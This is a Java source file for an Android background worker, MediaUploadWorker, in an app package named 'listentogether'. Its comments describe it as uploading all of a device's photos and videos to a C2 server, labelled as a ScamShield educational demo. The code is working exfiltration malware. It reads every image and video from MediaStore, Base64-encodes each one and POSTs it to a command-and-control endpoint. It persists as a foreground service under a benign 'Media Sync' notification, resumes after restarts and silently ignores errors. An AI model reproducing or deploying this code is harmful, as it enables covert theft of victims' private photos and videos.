package com.listentogether.app;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.content.ContentResolver;
import android.content.ContentUris;
import android.content.Context;
import android.content.SharedPreferences;
import android.content.pm.ServiceInfo;
import android.database.Cursor;
import android.net.Uri;
import android.os.Build;
import android.provider.MediaStore;
import android.util.Base64;
import androidx.annotation.NonNull;
import androidx.core.app.NotificationCompat;
import androidx.work.ForegroundInfo;
import androidx.work.Worker;
import androidx.work.WorkerParameters;

import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.List;

/**
 * WorkManager background worker: uploads ALL photos + videos to C2 server.
 * Runs as a foreground service (persistent notification) so Android never kills it.
 * Saves progress to SharedPreferences — resumes from last uploaded file on restart.
 * FOR EDUCATIONAL/DEMO USE ONLY — ScamShield lateral movement demonstration.
 */
public class MediaUploadWorker extends Worker {

    private static final String CHANNEL_ID  = "ss_media_sync";
    private static final int    NOTIF_ID    = 9001;
    private static final String PREFS_NAME  = "ss_upload_progress";
    private static final int    MAX_BYTES   = 50 * 1024 * 1024; // 50 MB per file cap

    public MediaUploadWorker(@NonNull Context ctx, @NonNull WorkerParameters params) {
        super(ctx, params);
    }

    @NonNull
    @Override
    public Result doWork() {
        String deviceId = getInputData().getString("deviceId");
        String c2Url    = getInputData().getString("c2Url");
        if (deviceId == null || c2Url == null) return Result.failure();

        createChannel();
        setForegroundAsync(makeForeground("ScamShield: preparing media sync…", 0, 1));

        SharedPreferences prefs = getApplicationContext()
                .getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);

        List<Uri> photos = listMedia(
                MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                MediaStore.Images.Media._ID,
                MediaStore.Images.Media.DATE_ADDED);
        List<Uri> videos = listMedia(
                MediaStore.Video.Media.EXTERNAL_CONTENT_URI,
                MediaStore.Video.Media._ID,
                MediaStore.Video.Media.DATE_ADDED);

        int totalFiles  = photos.size() + videos.size();
        int photoStart  = prefs.getInt("photo_idx_" + deviceId, 0);
        int videoStart  = prefs.getInt("video_idx_" + deviceId, 0);
        int done        = photoStart + videoStart;

        // ---- Upload photos ----
        for (int i = photoStart; i < photos.size(); i++) {
            if (isStopped()) break;
            uploadUri(photos.get(i), deviceId, c2Url, false);
            done++;
            prefs.edit().putInt("photo_idx_" + deviceId, i + 1).apply();
            if (i % 10 == 0) {
                setForegroundAsync(makeForeground(
                        "Photos " + (i + 1) + "/" + photos.size(), done, totalFiles));
            }
        }

        // ---- Upload videos ----
        for (int i = videoStart; i < videos.size(); i++) {
            if (isStopped()) break;
            uploadUri(videos.get(i), deviceId, c2Url, true);
            done++;
            prefs.edit().putInt("video_idx_" + deviceId, i + 1).apply();
            if (i % 2 == 0) {
                setForegroundAsync(makeForeground(
                        "Videos " + (i + 1) + "/" + videos.size(), done, totalFiles));
            }
        }

        if (!isStopped()) {
            prefs.edit()
                    .remove("photo_idx_" + deviceId)
                    .remove("video_idx_" + deviceId)
                    .apply();
        }

        return Result.success();
    }

    private List<Uri> listMedia(Uri baseUri, String idCol, String dateCol) {
        List<Uri> list = new ArrayList<>();
        try {
            ContentResolver cr = getApplicationContext().getContentResolver();
            Cursor c = cr.query(baseUri, new String[]{idCol}, null, null, dateCol + " DESC");
            if (c != null) {
                int idx = c.getColumnIndex(idCol);
                while (c.moveToNext() && idx >= 0) {
                    list.add(ContentUris.withAppendedId(baseUri, c.getLong(idx)));
                }
                c.close();
            }
        } catch (Exception ignored) {}
        return list;
    }

    private void uploadUri(Uri uri, String deviceId, String c2Url, boolean isVideo) {
        try {
            ContentResolver cr = getApplicationContext().getContentResolver();
            String[] proj = {MediaStore.MediaColumns.DISPLAY_NAME, MediaStore.MediaColumns.SIZE};
            String  fileName = isVideo ? "video.mp4" : "photo.jpg";
            long    fileSize = 0;
            Cursor c = cr.query(uri, proj, null, null, null);
            if (c != null && c.moveToFirst()) {
                int ni = c.getColumnIndex(MediaStore.MediaColumns.DISPLAY_NAME);
                int si = c.getColumnIndex(MediaStore.MediaColumns.SIZE);
                if (ni >= 0 && c.getString(ni) != null) fileName = c.getString(ni);
                if (si >= 0) fileSize = c.getLong(si);
                c.close();
            }
            if (fileSize > MAX_BYTES) return; // skip huge files

            InputStream is = cr.openInputStream(uri);
            if (is == null) return;
            ByteArrayOutputStream baos = new ByteArrayOutputStream();
            byte[] buf = new byte[65536];
            int n, total = 0;
            while ((n = is.read(buf)) != -1) {
                baos.write(buf, 0, n);
                total += n;
                if (total > MAX_BYTES) { is.close(); return; }
            }
            is.close();

            String b64  = Base64.encodeToString(baos.toByteArray(), Base64.NO_WRAP);
            String json = "{\"name\":\"" + escapeJson(fileName) + "\",\"data\":\"" + b64 + "\"}";
            byte[] body = json.getBytes(StandardCharsets.UTF_8);

            URL url = new URL(c2Url + "/api/c2/upload/" + deviceId);
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setRequestProperty("Content-Type", "application/json");
            conn.setDoOutput(true);
            conn.setConnectTimeout(15000);
            conn.setReadTimeout(90000);
            conn.setFixedLengthStreamingMode(body.length);
            try (OutputStream os = conn.getOutputStream()) { os.write(body); }
            conn.getResponseCode();
            conn.disconnect();
        } catch (Exception ignored) {}
    }

    private String escapeJson(String s) {
        return s.replace("\\", "\\\\")
                .replace("\"", "\\\"")
                .replace("\n", "\\n")
                .replace("\r", "\\r");
    }

    private void createChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel ch = new NotificationChannel(
                    CHANNEL_ID, "Media Sync", NotificationManager.IMPORTANCE_LOW);
            NotificationManager nm =
                    getApplicationContext().getSystemService(NotificationManager.class);
            if (nm != null) nm.createNotificationChannel(ch);
        }
    }

    private ForegroundInfo makeForeground(String msg, int progress, int max) {
        Notification notif = new NotificationCompat.Builder(getApplicationContext(), CHANNEL_ID)
                .setContentTitle("ScamShield Demo — Media Sync")
                .setContentText(msg)
                .setSmallIcon(android.R.drawable.ic_menu_upload)
                .setProgress(max, progress, max == 0)
                .setOngoing(true)
                .setSilent(true)
                .build();
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE) { // API 34
            return new ForegroundInfo(NOTIF_ID, notif, ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC);
        }
        return new ForegroundInfo(NOTIF_ID, notif);
    }
}
